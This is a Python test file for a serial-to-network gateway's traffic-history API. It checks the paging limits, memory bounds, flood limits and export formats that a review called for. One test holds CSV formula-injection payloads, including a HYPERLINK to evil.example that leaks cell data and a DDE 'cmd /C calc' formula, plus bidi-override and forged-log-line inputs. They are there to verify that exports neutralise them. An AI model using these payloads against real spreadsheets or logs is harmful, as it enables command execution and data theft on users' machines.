"""What bounds the traffic history's reads and downloads (the review of #211): each check
comes from one of the review's reproducers. In this process (tests/_asgi.py), on
histories made here (tests/_history_data.py's clock).

Checked:
  * H1: an events page does its reading, Modbus decoding, text and JSON in the history's
    own threads: the event loop stalls far less than the review measured (seconds) while
    the heaviest pages are made (16 KB records with text, 1 KB records with Modbus); an
    answer is about PAGE_BYTES at most and says where to go on, without a gap;
  * H2, H3, M4: a download keeps little memory whatever the range: Modbus text of many
    request/response pairs, pcapng and candump of many sessions without traffic, the
    session lists of many sessions (tracemalloc peaks);
  * M1: a viewer's flood of slow pages leaves the default thread pool (serial ports,
    config saves) free, ends quickly (a newer page of the same line ends the older one at
    its next block) and answers 200 or 429; another user goes on meanwhile; the limits per
    user and for everybody;
  * M2: reading (events, sessions, the session lists) never seals the block a line is
    collecting; a download does at most once in FLUSH_EVERY_S;
  * M3, L3, L4: CSV cells that a spreadsheet would run as formulas get a ', the file has a
    BOM, the CAN id has no flag bits;
  * M5: BLF over BLF_RECORDS_MAX records is refused before the first byte, a cancelled one
    stops, one without room on the data disk is refused (507 over HTTP);
  * M6: the session table of closed segments is folded once;
  * M7, L6: Follow jumps to the newest page when a page comes back full; the delete
    confirmation fills the line's name in the script (no HTML entities);
  * L1: a time out of the years 1..9999 is 400, not 500;
  * L2: line separators and bidi controls neither start a line in a text or JSON Lines
    download nor show raw in the text of an event;
  * L5: a pcapng packet's own comment comes first, the events before it are capped;
  * L7: HEAD of a download answers its headers, makes nothing and is not audited;
  * L8: a gap a store wrote before the first look is sent, and so are those of a store
    opened again;
  * L9: a download closed early is closed in a worker thread;
  * L10: a viewer's events carry no meta.

S2N_STALL_MAX (seconds, default 0.5: room for a slow CI runner; the review measured 2 to
24 s) bounds the event loop's longest stall in H1; the review's target is 50 ms, which the
run prints.

Run: python3 tests/test_history_bounds.py
"""
import asyncio
import csv
import io
import json
import os
import random
import shutil
import struct
import tempfile
import threading
import time
import tracemalloc
import types
from concurrent.futures import Future

from _asgi import App

import _history_data as data
import test_history_web as tw

from ser2netweb import storage
from ser2netweb.engine.modbus import rtu_wrap
from ser2netweb.history import export as hx
from ser2netweb.history.reader import HistoryReader
from ser2netweb.history.store import HistoryStore
from ser2netweb.web.routes import history as hroutes

STALL_MAX = float(os.environ.get("S2N_STALL_MAX", "0.5"))
T = tw.TOKENS


def new_store(folder, key, kind="mapping", segment_bytes=None):
    clock = data.Clock()
    return HistoryStore(os.path.join(folder, key), key, limit=500 * 1024 * 1024, label=key,
                        kind=kind, wall_ns=clock.wall, ref_ns=clock.ref,
                        segment_bytes=segment_bytes)


def peak_of(reader, fmt, **opts):
    """(bytes out, pieces, the biggest piece, tracemalloc's peak) of a download, the
    reader warm (its segments and session table read before, as a server's reader has
    them, its block cache small): what the download itself holds."""
    reader.CACHE_BLOCKS = 2
    reader.session_table()
    tracemalloc.start()
    out = pieces = biggest = 0
    try:
        for piece in hx.iter_export(reader, fmt, **opts):
            out += len(piece)
            pieces += 1
            biggest = max(biggest, len(piece))
        return out, pieces, biggest, tracemalloc.get_traced_memory()[1]
    finally:
        tracemalloc.stop()


async def warm_anyio():
    """anyio's asyncio backend imported (Request.is_disconnected's first call imports it on
    the event loop: once per process, no history work; a server has it from its first
    streamed answer)."""
    import anyio
    with anyio.CancelScope() as cs:
        cs.cancel()
        await asyncio.sleep(0)


async def stall_during(coro):
    """(the coroutine's result, the event loop's longest stall meanwhile in s)."""
    gaps, stop = [0.0], [False]

    async def ticker():
        last = time.perf_counter()
        while not stop[0]:
            await asyncio.sleep(0.005)
            now = time.perf_counter()
            gaps.append(now - last - 0.005)
            last = now
    t = asyncio.ensure_future(ticker())
    await asyncio.sleep(0.02)
    try:
        return await coro, max(gaps)
    finally:
        stop[0] = True
        await t


def get(a, path, token):
    return a._call("GET", path, None, {"Authorization": f"Bearer {token}"}, "127.0.0.1",
                   "127.0.0.1:8080")


# ---------------------------------------------------------------------------- H1
def test_loop_stays_free(a):
    big, rtu = "m-a000000000aa", "m-a000000000ac"
    folder = a.state.history.folder
    st = new_store(folder, big)
    sid = st.open_session("raw", "10.0.0.5:1", "x", "operator")
    rng = random.Random(1)
    for _ in range(int(os.environ.get("S2N_BIG_RECORDS", "700"))):
        st.to_device(sid, rng.randbytes(16384))
    st.close_session(sid, "client-closed")
    st.close()
    st = new_store(folder, rtu)
    sid = st.open_session("raw", "10.0.0.5:2", "x", "operator")
    for i in range(1500):
        st.to_device(sid, rtu_wrap(1, bytes([16, 0, i & 0xFF, 0, 125, 250]) + rng.randbytes(250)))
        st.from_device(rtu_wrap(1, bytes([16, 0, i & 0xFF, 0, 125])), sid)
        st.to_device(sid, rng.randbytes(1000))
    st.close_session(sid, "client-closed")
    st.close()
    a.loop.run_until_complete(warm_anyio())
    worst = 0.0
    for key, query in ((big, "limit=5000&text=1"), (big, "limit=500&modbus=1"),
                       (rtu, "limit=5000&modbus=1&text=1"), (rtu, "limit=500&modbus=1")):
        path = f"/api/v1/history/{key}/events?order=asc&{query}"
        (st_, h, body), stall = a.loop.run_until_complete(stall_during(get(a, path, T["reader"])))
        assert st_ == 200, (st_, body[:200])
        doc = json.loads(body)
        print(f"  {key} {query}: {len(body) / 1e6:.1f} MB, {len(doc['events'])} events, "
              f"longest event-loop stall {stall * 1000:.0f} ms")
        worst = max(worst, stall)
        assert len(body.encode()) <= hroutes.PAGE_BYTES * 1.05, len(body)
        if key == rtu and "modbus" in query:
            assert any(e.get("modbus") for e in doc["events"]), "decoded in the worker"
    assert worst < STALL_MAX, f"the event loop stalled {worst:.3f} s"
    # the size cap: cut short, "next" goes on without a gap or a repeat
    st_, _h, body = a.loop.run_until_complete(get(
        a, f"/api/v1/history/{big}/events?order=asc&limit=5000&text=1", T["reader"]))
    first = json.loads(body)
    assert not first["complete"] and first["full"] and first["next"], \
        {k: first[k] for k in ("complete", "full", "next")}
    st_, _h, body = a.loop.run_until_complete(get(
        a, f"/api/v1/history/{big}/events?order=asc&limit=5000&text=1&cursor={first['next']}",
        T["reader"]))
    second = json.loads(body)
    assert second["events"][0]["no"] == int(first["next"]) + 1 == first["events"][-1]["no"] + 1
    print(f"H1: pages made off the event loop (longest stall {worst * 1000:.0f} ms, target "
          f"50 ms), about {hroutes.PAGE_BYTES >> 20} MB at most and going on from there  OK")


# ---------------------------------------------------------------------------- H2 H3 M4
def test_download_memory():
    tmp = tempfile.mkdtemp(prefix="s2n-bounds-")
    try:
        gw, many, bus = "m-a000000000bb", "m-a000000000bc", "c-b000000000bd"
        st = new_store(tmp, gw)
        sid = st.open_session("modbus-tcp", "10.0.0.7:5020", "", "")
        for i in range(10000):
            st.to_device(sid, rtu_wrap(1, bytes([3, 0, i & 0xFF, 0, 10])))
            st.from_device(rtu_wrap(1, bytes([3, 20]) + bytes(20)), sid)
        st.close_session(sid, "client-closed")
        st.close()
        st = new_store(tmp, many)
        for i in range(20000):
            sid = st.open_session("raw", f"10.0.{i >> 8 & 255}.{i & 255}:40000", "", "")
            st.close_session(sid, "client-closed", bytes_in=0, bytes_out=0)
        sid = st.open_session("raw", "10.0.0.1:1", "", "")
        st.to_device(sid, b"x")   # (one packet at the end)
        st.close_session(sid, "client-closed")
        st.close()
        st = new_store(tmp, bus, kind="can")
        for i in range(10000):
            sid = st.open_session("native", f"10.1.{i >> 8 & 255}.{i & 255}:29536", "", "")
            st.close_session(sid, "client-closed", frames_in=0, frames_out=0)
        st.close()
        limit = float(os.environ.get("S2N_EXPORT_PEAK_MB", "3")) * 1024 * 1024
        r = HistoryReader(os.path.join(tmp, gw))
        out, _n, _b, peak = peak_of(r, "text", modbus=True)
        print(f"  Modbus text of 10000 pairs: {out / 1e6:.1f} MB out, peak {peak / 1e6:.1f} MB")
        assert peak < limit, peak
        r.close()
        r = HistoryReader(os.path.join(tmp, many))
        for fmt in ("pcapng", "sessions-csv", "sessions-json"):
            out, _n, _b, peak = peak_of(r, fmt)
            print(f"  {fmt} of 20000 sessions: {out / 1e6:.1f} MB out, peak {peak / 1e6:.1f} MB")
            assert peak < limit, (fmt, peak)
        rows = list(csv.reader(io.StringIO(b"".join(hx.iter_export(r, "sessions-csv"))
                                           .decode("utf-8-sig"))))
        assert len(rows) == 1 + 20001 and rows[1][0] == "1", (len(rows), rows[1][:2])
        doc = json.loads(b"".join(hx.iter_export(r, "sessions-json")))
        assert len(doc["sessions"]) == 20001 and doc["key"] == many
        r.close()
        r = HistoryReader(os.path.join(tmp, bus))
        out, pieces, biggest, peak = peak_of(r, "candump")
        print(f"  candump of 10000 sessions, no frame, no from: {pieces} pieces, the biggest "
              f"{biggest / 1e3:.0f} kB, peak {peak / 1e6:.1f} MB")
        assert peak < limit and pieces > 3 and biggest < 1024 * 1024, (pieces, biggest, peak)
        r.close()
    finally:
        shutil.rmtree(tmp, ignore_errors=True)
    print("H2 H3 M4: downloads stream Modbus, notes and session lists in little memory  OK")


# ---------------------------------------------------------------------------- M1
def test_pool_flood(a):
    key = "m-a000000000ab"
    st = new_store(a.state.history.folder, key)
    sid = st.open_session("raw", "10.0.0.5:1", "", "")
    for i in range(6000):
        st.from_device(b"%08d\r\n" % i)
        if i % 20 == 19:
            st.flush().result()   # (300 blocks)
    st.close_session(sid, "client-closed")
    st.close()
    original = HistoryReader._block

    def slow(self, info, ref):   # (a slow SD card: 10 ms a block)
        time.sleep(0.01)
        return original(self, info, ref)
    HistoryReader._block = slow
    try:
        path = f"/api/v1/history/{key}/events?type=mark&order=asc"   # (matches nothing)

        async def one(token):
            t0 = time.perf_counter()
            status, _h, body = await get(a, path, token)
            return status, time.perf_counter() - t0, body

        async def main():
            status, took, _ = await one(T["viewer"])
            assert status == 200 and took > 1.0, (status, took)   # (the setup is slow)
            t0 = time.perf_counter()
            flood = [asyncio.ensure_future(one(T["viewer"])) for _ in range(40)]
            await asyncio.sleep(0.3)
            t1 = time.perf_counter()
            await asyncio.to_thread(lambda: None)
            pool_wait = time.perf_counter() - t1
            other = await one(T["operator"])
            res = await asyncio.gather(*flood)
            return took, pool_wait, other, res, time.perf_counter() - t0

        took, pool_wait, other, res, flood_s = a.loop.run_until_complete(main())
        statuses = sorted({s for s, _t, _b in res})
        cancelled = sum(1 for s, _t, b in res if s == 200 and json.loads(b)["cancelled"])
        print(f"  one slow page {took:.1f} s; 40 at once by one viewer: statuses {statuses}, "
              f"{cancelled} ended by a newer one, all done in {flood_s:.1f} s; the default "
              f"pool's job waited {pool_wait * 1000:.0f} ms; another user's page "
              f"{other[0]} in {other[1]:.1f} s")
        assert set(statuses) <= {200, 429}, statuses
        assert pool_wait < 0.5, pool_wait   # (the review: 18.6 s)
        assert other[0] == 200 and other[1] < 6, other[:2]   # (its own 3 s scan)
        assert cancelled >= 1 and flood_s < 12, (cancelled, flood_s)

        # a newer page of the same user and line ends the older one at its next block
        async def newer():
            older = asyncio.ensure_future(one(T["operator"]))
            await asyncio.sleep(0.5)
            t0 = time.perf_counter()
            newest = asyncio.ensure_future(one(T["operator"]))
            first = await older
            return first, time.perf_counter() - t0, await newest
        first, ended_after, _last = a.loop.run_until_complete(newer())
        doc = json.loads(first[2])
        assert first[0] == 200 and doc["cancelled"] and not doc["complete"] and doc["next"], doc
        assert ended_after < 1.0, ended_after   # (else its 3 s budget)
    finally:
        HistoryReader._block = original

    # the limits: per user and for everybody, a place given back
    w = hroutes.Work()

    async def limits():
        assert await w.enter("read", "ali") and await w.enter("read", "ali")
        assert not await w.enter("read", "ali", wait_s=0.1), "a user's third waits, then no"
        for n in range(hroutes.ALL_READS - 2):
            assert await w.enter("read", f"u{n}")
        assert not await w.enter("read", "veli", wait_s=0.1), "everybody's limit"
        w.leave("read", "u0")
        assert await w.enter("read", "veli", wait_s=0.1)
        assert await w.enter("download", "ali"), "downloads count apart"
    asyncio.run(limits())
    w.close()
    print(f"M1: a viewer's flood leaves the default pool free ({pool_wait * 1000:.0f} ms) and "
          f"ends in {flood_s:.1f} s, a newer page ends the older at once, limits per user "
          "and for all  OK")


# ---------------------------------------------------------------------------- M2
class FakeStore:
    def __init__(self):
        self.flushes = self.heads = 0

    def _done(self, value=None):
        f = Future()
        f.set_result(value)
        return f

    def flush(self):
        self.flushes += 1
        return self._done()

    def chain_head(self):
        self.heads += 1
        return self._done(None)

    def usage(self):
        return {}


def test_reads_do_not_flush(a):
    fake = FakeStore()
    real = a.state.history.store
    a.state.history.store = lambda key: fake if key == data.MAPPING_KEY else real(key)
    try:
        base = f"/api/v1/history/{data.MAPPING_KEY}"
        for _ in range(10):
            assert tw.api(a, "GET", base + "/events?order=desc", T["viewer"])[0] == 200
            assert tw.api(a, "GET", base + "/sessions", T["viewer"])[0] == 200
            assert tw.api(a, "GET", base + "/export?format=sessions-csv", T["viewer"])[0] == 200
        assert fake.flushes == 0 and fake.heads == 0, vars(fake)
        for _ in range(5):
            assert tw.api(a, "GET", base + "/export?format=text", T["operator"])[0] == 200
        assert fake.flushes == 1, vars(fake)   # (once in FLUSH_EVERY_S)
    finally:
        del a.state.history.store
    print("M2: reading never seals a line's block; downloads at most once in "
          f"{hroutes.FLUSH_EVERY_S:.0f} s  OK")


# ---------------------------------------------------------------------------- M3 L2 L3
def test_csv_and_text_safety():
    tmp = tempfile.mkdtemp(prefix="s2n-bounds-")
    try:
        key = "m-a000000000cc"
        st = new_store(tmp, key)
        sid = st.open_session("raw", "=1+2@10.0.0.5:1", "=cmd|' /C calc'!A0", "operator")
        evil = [b'=HYPERLINK("http://evil.example/?"&A1,"details")', b"+1+cmd|' /C calc'!A0",
                b"@SUM(1+1)", b"-2+3", b"\tTAB", "＝1+1".encode()]
        for e in evil:
            st.from_device(e, sid)
        st.from_device("ok # 2027-01-15 08:00:00.000Z #0 - event fake admin=yes"
                       "‮".encode(), sid)
        st.close_session(sid, "=reason", bytes_in=0, bytes_out=0)
        st.close()
        r = HistoryReader(os.path.join(tmp, key))
        raw = b"".join(hx.iter_export(r, "csv"))
        assert raw.startswith(hx.BOM), raw[:10]
        rows = list(csv.DictReader(io.StringIO(raw.decode("utf-8-sig"))))
        texts = [row["text"] for row in rows if row["type"] == "from_device"]
        risky = ("=", "+", "-", "@", "\t", "\r", "\uff1d", "\uff0b", "\uff0d", "\uff20")
        assert all(not t.startswith(risky) for t in texts), texts
        assert [t[:2] for t in texts[:len(evil)]] == ["'=", "'+", "'@", "'-", "␉T", "'\uff1d"], \
            texts   # (a TAB is a symbol in the text column already)
        assert hx.csv_cell("\tx") == "\\u0009x" and hx.csv_cell("\uff20x") == "'\uff20x"
        assert all(row["hex"] == "" or not row["hex"].startswith("'") for row in rows)
        assert rows[0]["user"].startswith("'=") and rows[0]["address"].startswith("'="), rows[0]
        srows = list(csv.DictReader(io.StringIO(
            b"".join(hx.iter_export(r, "sessions-csv")).decode("utf-8-sig"))))
        assert srows[0]["user"].startswith("'=") and srows[0]["reason"] == "'=reason", srows[0]
        text = b"".join(hx.iter_export(r, "text", content="both")).decode()
        assert " " not in text and "‮" not in text
        assert len(text.splitlines()) == len(text.split("\n")) - 1 == 3 + 2 + len(evil) + 1
        assert not any(line.startswith("# 2027") for line in text.splitlines())
        for line in b"".join(hx.iter_export(r, "jsonl")).decode().split("\n")[:-1]:
            assert " " not in line and "‮" not in line
            json.loads(line)
        assert " " not in hx.text_of("a b‮c".encode())
        assert "\x85" not in hx.text_of(b"a\x85b", "iso-8859-1")
        assert hx.csv_cell(5) == 5 and hx.csv_cell("ok") == "ok"
        r.close()
    finally:
        shutil.rmtree(tmp, ignore_errors=True)
    print("M3 L2 L3: CSV cells never formulas (a BOM, the hex exact); line separators and "
          "bidi controls start no line in text or JSON Lines and show as symbols  OK")


# ---------------------------------------------------------------------------- M5
def test_blf_bounds(a):
    try:
        hx.check("blf", "can")
    except hx.FormatUnavailable:
        print("M5: BLF skipped (python-can is not installed)")
        return
    tmp = tempfile.mkdtemp(prefix="s2n-bounds-")
    try:
        key = "c-b000000000dd"
        st = new_store(tmp, key, kind="can")
        from ser2netweb.can.frame import Frame
        for b in range(30):
            st.can_rx([Frame(i, data.START + i * 1_000_000, 0, 0x100 + (i & 0xFF), 0, 2,
                             b"\x01\x02", 0) for i in range(b * 100, b * 100 + 100)])
            st.flush().result()
        st.close()
        r = HistoryReader(os.path.join(tmp, key))
        assert hx.records_in(r, None, None) >= 3000
        saved = hx.BLF_RECORDS_MAX
        hx.BLF_RECORDS_MAX = 1000
        try:
            try:
                hx.iter_export(r, "blf")
                raise AssertionError("over BLF_RECORDS_MAX: refused")
            except ValueError as e:
                assert "candump" in str(e), e
        finally:
            hx.BLF_RECORDS_MAX = saved
        cancel = threading.Event()
        cancel.set()
        try:
            b"".join(hx.iter_export(r, "blf", cancel=cancel, tmp_dir=tmp))
            raise AssertionError("cancelled: ExportError")
        except hx.ExportError:
            pass
        assert b"".join(hx.iter_export(r, "blf", tmp_dir=tmp))[:4] == b"LOGG"
        tw.fill(a)
        real = storage.check_space

        def full(path, resuming=False):
            raise storage.LowSpace(28, "the disk is almost full")
        storage.check_space = full
        try:
            try:
                hx.iter_export(r, "blf", tmp_dir=tmp)
                raise AssertionError("no room: refused before the first byte")
            except storage.LowSpace:
                pass
            status, body, _h = tw.api(a, "GET", f"/api/v1/history/{data.BUS_KEY}/export?"
                                      "format=blf", T["operator"])
            assert status == 507, (status, body)
        finally:
            storage.check_space = real
        r.close()
    finally:
        shutil.rmtree(tmp, ignore_errors=True)
    print("M5: BLF capped before the first byte, cancelled between batches, made on the data "
          "disk only with room (507)  OK")


# ---------------------------------------------------------------------------- M6
def test_session_table_kept():
    tmp = tempfile.mkdtemp(prefix="s2n-bounds-")
    try:
        key = "m-a000000000ee"
        st = new_store(tmp, key, segment_bytes=64 * 1024)
        for i in range(6000):
            sid = st.open_session("raw", f"10.0.{i >> 8 & 255}.{i & 255}:40000", "", "")
            st.from_device(b"%06d " % i * 8, sid)
            st.close_session(sid, "client-closed", bytes_in=0, bytes_out=0)
        st.close()
        r = HistoryReader(os.path.join(tmp, key))
        folds = []
        real = r._fold_segment
        r._fold_segment = lambda fold, n, info: (folds.append(n), real(fold, n, info))[1]
        t0 = time.perf_counter()
        first = r.session_table()
        t1 = time.perf_counter()
        n_first = len(folds)
        second = r.session_table()
        t2 = time.perf_counter()
        assert n_first == len(r.segments()) >= 3, (n_first, len(r.segments()))
        assert len(folds) == n_first, "closed segments are folded once"
        assert first == second and len(first) == 6000
        second[1]["user"] = "changed"
        assert r.session_table()[1].get("user") != "changed", "a copy is handed out"
        assert set(r.session_info([5, 10, 999999])) == {5, 10}
        print(f"  {len(r.segments())} segments, 6000 sessions: first {(t1 - t0) * 1000:.0f} ms, "
              f"then {(t2 - t1) * 1000:.0f} ms")
        r.close()
    finally:
        shutil.rmtree(tmp, ignore_errors=True)
    print("M6: the session table of closed segments is folded once and kept  OK")


# ---------------------------------------------------------------------------- M7 L6
def test_follow_and_confirm(a, admin):
    root = os.path.join(os.path.dirname(os.path.abspath(__file__)), "..", "ser2netweb", "web")
    with open(os.path.join(root, "static", "history.js"), encoding="utf-8") as fh:
        js = fh.read()
    assert 'self.behind = hi;' in js and 'self.load("newest")' in js and "d.full" in js
    assert 'self.t("follow_skipped", lo - self.behind - 1)' in js
    assert 'this.t("confirm_delete", this.label)' in js
    assert "clean(text)" in js and "\\u202a-\\u202e" in js
    st, page, _ = tw.ui(a, admin, "GET", f"/history/{data.MAPPING_KEY}")
    assert st == 200
    texts = page.split('data-texts="', 1)[1].split('"', 1)[0]
    import html
    doc = json.loads(html.unescape(texts))
    assert "{0}" in doc["confirm_delete"] and "&#" not in doc["confirm_delete"], doc
    assert "{0}" in doc["follow_skipped"]
    print("M7 L6: Follow jumps to the newest page when it falls behind (and says so); the "
          "delete confirmation's name is filled in by the script  OK")


# ---------------------------------------------------------------------------- L1 L7 L10
def test_probes_head_meta(a):
    base = f"/api/v1/history/{data.MAPPING_KEY}"
    for q in ("from=99999999999999999999999999", "from=-99999999999999999999",
              "from=10000-01-01T00:00:00Z", "to=999999999999999999999"):
        for call in ("export?format=sessions-csv&", "events?", "sessions?"):
            status, body, _ = tw.api(a, "GET", f"{base}/{call}{q}", T["viewer"])
            assert status == 400, (call, q, status, body)
    status, _b, _h = tw.api(a, "GET", f"{base}/export?format=sessions-csv&"
                                      "from=9999-12-31T23:59:59Z&to=9999-12-31T23:59:59Z",
                            T["viewer"])
    assert status == 200
    # HEAD: the headers, nothing made, no audit
    made = []
    real = hx.iter_export

    def counted(*args, **kw):
        it = real(*args, **kw)

        def pieces():
            made.append(1)
            yield from it
        return pieces()
    hx.iter_export = counted
    try:
        before = len(a.state.read_audit())
        status, h, body = a.call("HEAD", f"{base}/export?format=text",
                                 headers={"Authorization": f"Bearer {T['reader']}"})
        assert status == 200 and body == "", (status, body[:80])
        assert "attachment" in (tw.header(h, "content-disposition") or ""), h
        assert not made and len(a.state.read_audit()) == before, "HEAD made nothing, no audit"
        status, _h, _b = a.call("HEAD", f"{base}/export?format=text",
                                headers={"Authorization": f"Bearer {T['viewer']}"})
        assert status == 403
        status, _h, _b = a.call("HEAD", f"{base}/export?format=nope",
                                headers={"Authorization": f"Bearer {T['reader']}"})
        assert status == 400
    finally:
        hx.iter_export = real
    # a viewer gets no meta (a gateway's unit id, a point's name)
    key = "m-a000000000ff"
    st = new_store(a.state.history.folder, key)
    sid = st.open_session("modbus-tcp", "10.0.0.7:5020", "", "")
    st.from_device(rtu_wrap(7, bytes([3, 2, 0, 1])), sid, unit=7, tid=5, point="pump")
    st.close_session(sid, "client-closed")
    st.close()
    status, doc, _ = tw.api(a, "GET", f"/api/v1/history/{key}/events", T["viewer"])
    assert status == 200 and doc["events"] and not any("meta" in e for e in doc["events"]), doc
    status, doc, _ = tw.api(a, "GET", f"/api/v1/history/{key}/events", T["operator"])
    assert any(e.get("meta", {}).get("point") == "pump" for e in doc["events"]), doc
    print("L1 L7 L10: times out of range 400; HEAD of a download makes nothing and is not "
          "audited; viewers get no meta  OK")


# ---------------------------------------------------------------------------- L5
def test_pcapng_comments():
    tmp = tempfile.mkdtemp(prefix="s2n-bounds-")
    try:
        key = "m-a000000000a5"
        st = new_store(tmp, key)
        for i in range(40):
            sid = st.open_session("raw", f"10.0.0.{i}:1", "", "")
            st.close_session(sid, "client-closed", bytes_in=0, bytes_out=0)
        sid = st.open_session("raw", "10.0.9.9:1", "ğüşiöç" * 40, "")
        st.to_device(sid, b"x")
        st.close_session(sid, "client-closed")
        st.close()
        r = HistoryReader(os.path.join(tmp, key))
        blob = b"".join(hx.iter_export(r, "pcapng", label="ş" * 300))
        r.close()
        i, packets = 0, []
        while i < len(blob):
            kind, size = struct.unpack_from("<II", blob, i)
            body = blob[i + 8:i + size - 4]
            if kind == 1:   # IDB: its name cut on a character
                at = 8
                code, n = struct.unpack_from("<HH", body, at)
                assert code == 2 and n <= 255
                body[at + 4:at + 4 + n].decode("utf-8")
            if kind == 6:
                cap = struct.unpack_from("<I", body, 12)[0]
                at, comments = 20 + cap + (-cap % 4), []
                while at + 4 <= len(body):
                    code, n = struct.unpack_from("<HH", body, at)
                    if code == 0:
                        break
                    if code == 1:
                        comments.append(body[at + 4:at + 4 + n].decode("utf-8"))
                    at += 4 + n + (-n % 4)
                packets.append((cap, comments))
            i += size
        cap, comments = next(p for p in packets if p[0])
        assert comments[0].startswith("#41 10.0.9.9:1") and "net>ser" in comments[0], comments[:2]
        assert len(comments) == 1 + hx.NOTES_PER_PACKET + 1, len(comments)
        assert comments[-1].startswith("... ") and "more events" in comments[-1], comments[-1]
        assert hx.utf8_cut("ğ" * 600, 1024).decode("utf-8") == "ğ" * 512
    finally:
        shutil.rmtree(tmp, ignore_errors=True)
    print("L5: a pcapng packet's own comment first, the events before it capped, UTF-8 cut "
          "on a character  OK")


# ---------------------------------------------------------------------------- L8 L9
def test_gap_baseline_and_close_thread():
    from ser2netweb import notify

    class Store:
        def __init__(self, gaps):
            self.u = {"paused": "", "totals": {"gaps": gaps, "bytes": 10 * gaps}}

        def usage(self):
            return self.u

    stores = {"m-x1": Store(1)}
    sent = []
    hist = types.SimpleNamespace(present=lambda: {"m-x1": ("mapping", "PLC-9", {})},
                                 store=lambda key: stores[key])
    state = types.SimpleNamespace(history=hist, log=lambda m: None)
    n = notify.Notifier(state)
    n.emit = lambda event, key, name, detail="", **kw: sent.append(event)
    n.check_history(1000.0)
    assert sent == ["history_gap"], "a gap written before the first look is sent"
    n.check_history(1030.0)
    assert sent == ["history_gap"], "not again"
    stores["m-x1"].u["totals"] = {"gaps": 3, "bytes": 30}
    n.check_history(1060.0)
    stores["m-x1"] = Store(1)   # (switched off and on: a new store counts from 0)
    n.check_history(1090.0)
    assert sent == ["history_gap"] * 3, sent

    closed_in = []

    def pieces():
        try:
            yield b"a"
            yield b"b"
        finally:
            closed_in.append(threading.current_thread())
    it = pieces()
    next(it)
    pull = hroutes._Pull(it)
    pull.stop()
    for _ in range(100):
        if closed_in:
            break
        time.sleep(0.01)
    assert closed_in and closed_in[0] is not threading.current_thread(), closed_in
    assert pull.cancel.is_set() and pull.next() is None
    print("L8 L9: gaps written before the first look and by a store opened again are sent; a "
          "download closed early is closed in a worker thread  OK")


if __name__ == "__main__":
    test_download_memory()
    test_csv_and_text_safety()
    test_session_table_kept()
    test_pcapng_comments()
    test_gap_baseline_and_close_thread()
    with App(tw.config()) as a:
        tw.fill(a)
        admin = tw.sign_in(a, "admin")
        test_probes_head_meta(a)
        test_follow_and_confirm(a, admin)
        test_reads_do_not_flush(a)
        test_loop_stays_free(a)
        test_pool_flood(a)
    with App(tw.config()) as a:
        test_blf_bounds(a)
    print("\nPASS: the traffic history's reads and downloads are bounded")
